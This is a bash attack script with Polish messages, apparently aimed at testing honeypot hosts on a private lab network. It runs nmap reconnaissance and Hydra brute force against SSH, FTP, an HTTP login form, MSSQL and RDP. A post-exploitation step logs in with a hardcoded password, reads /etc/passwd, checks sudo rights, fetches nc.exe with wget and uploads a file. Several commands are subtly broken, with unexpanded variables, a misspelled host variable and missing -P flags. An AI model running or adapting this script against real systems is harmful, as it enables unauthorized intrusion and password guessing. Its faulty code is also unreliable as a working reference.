#!/usr/bin/env bash

set -euo pipefail

LINUX_TARGET="10.66.0.10"

WINDOWS_TARGET="10.66.0.20"

OUTDIR="./honeypot_test"

USERS_LIST="/wordlists/users.txt"

PASSWORDS_LIST="/wordlists/passwords.txt"

FTP_USER="anonymous"

FTP_PASS="guest"

RDP_USER="administrator"

MSSQL_USER="sa"

mkdir -p "$OUTDIR"
recon() {
    echo "Skan polaczeniowy TCP connect(-sT) na Linux target..."
    nmap -sT -p 22,23 -Pn -oN "$OUTDIR/nmap_sT_linux.txt" "$LINUX_TARGET"
    echo "Skan polaczeniowy TCP connect(-sT) na Windows target: "
    nmap -sT -p 21,80,1433,3389 -Pn -oN "$OUTDIR/nmap_sT_win.txt" "$WINDOWS_TARGET"
    echo "Skan polotwarty SYN(-sS) na Linux target..."
    nmap -sS -p 22,23 -sV -O -Pn -oN "$OUTDIR/nmap_sS_linux.txt" "$LINUX_TARGET"
    echo "Skan polotwarty SYN(-sS) na Windows target..."
    nmap -sS -p 21,80,1433,3389 -sV -O -Pn -oN "$OUTDIR/nmap_sS_win.txt" "$WINDOWS_TARGET"
}

bruteforce_ssh() {
    echo "Hydra brute force ssh na linux: "
    hydra -L "$USERS_LIST" -P "$PASSWORDS_LIST" \
	-t 4 -f -o "$OUTDIR/hydra_ssh.txt" \
	ssh://"$LINUX_TARGET"
}

post_exploitation() {
    local USER="$1"
    local PASS="$2"
    echo "Nawiazywanie sesji ssh jako $USER..."
    sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no "$USER@$LINUX_TARGET" bash -s <<'REMOTE_CMDS'
    echo "Komendy rozpoznawcze na hoscie"
    whoami
    id
    uname -a
    hostname
    ip a 2>/dev/null || ifconfig
    cat /etc/passwd
    ps aux
    cat /etc/os-release 2>/dev/null
    netstat -tulnp 2>/dev/null || ss -tulnp
    sudo -l 2>/dev/null || true
    echo "Proba pobrania narzedzia (wget): "
    wget -q http://"$WINDOWS_TARGET"/tools/nc.exe -O /tmp/nc.exe || echo "wget nieudany(oczekiwane w honeypocie)"
REMOTE_CMDS
    echo "Upload pliku przez scp"
    echo "to jest plik testowy do uploadu" > "$OUTDIR/payload_test.txt"
    sshpass -p "$PASS" scp -o StrictHostKeyChecking=no "$OUTDIR/payload_test.txt" "$USER@$LINUX_TARGET":/tmp/payload_test.txt
}

bruteforce_ftp() {
    echo "Proba logowania FTP (anonymous + brute force)..."
    ftp -inv "$WINDOWS_TARGET" <<EOF
user $FTP_USER $FTP_PASS
ls
bye
EOF
    hydra -l admin -P "PASSWORDS_LIST" -t 4 -f -o "$OUTDIR/hydra_ftp.txt"
ftp://"$WINDOWS_TARGET"
}
bruteforce_http() {
    echo "Proba logowania do panelu HTTP/IIS (formularz)..."
    hydra -l admin "$PASSWORDS_LIST" -t 4 -f \
	-o "$OUTDIR/hydra_http.txt" \
	"$WINDOWS_TARGET" http-post-form \
	"/login.aspx:username=^USER^&password=^PASS^:F=incorrect"
}

bruteforce_mssql() {
    echo "Brute force MSSQL(sa)..."
    hydra -l "$MSSQL_USER" -P "$PASSWORDS_LIST" \
	-t 4 -f -o "$OUTDIR/hydra_mssql.txt" \
	mssql://"$WINDOWS_TARGET"
}

bruteforce_rdp() {
    echo "Brute force rdp..."
    hydra -l "$RDP_USER" "$PASSWORDS_LIST" \
	-t 1 -f -o "$OUTDIR/hydra_rdp.txt" \
	rdp://"WINDDOWS_TARGET"
}

fingerprinting() {
    echo "Analiza cech wskazujaych na honeypot..."

    echo "Banner grabbing: "
    for port in 21 22 23 80 1433 3389; do
	timeout 3 bash -c "echo | nc -w 2 $WINDOWS_TARGET $port" 2>/dev/null || true
	timeout 3 bash -c "echo | nc -w 2 $LINUX_TARGET $port" 2>/dev/null || true
    done

    echo "nmap: wersje usług, skrypty detekcyjne i os fingerprint"
    nmap -sV -sC -O --version-intensity 9 -p 21,22,23,80,1433,3389 \
	-oN "$OUTDIR/fingerprint_nmap.txt" "LINUX_TARGET" "$WINDOWS_TARGET"
}

main() {
    recon
    bruteforce_ssh
    post_exploitation "admin" "Backup2024!"
    bruteforce_ftp
    bruteforce_http
    bruteforce_mssql
    bruteforce_rdp
    fingerprinting
}

main "$@"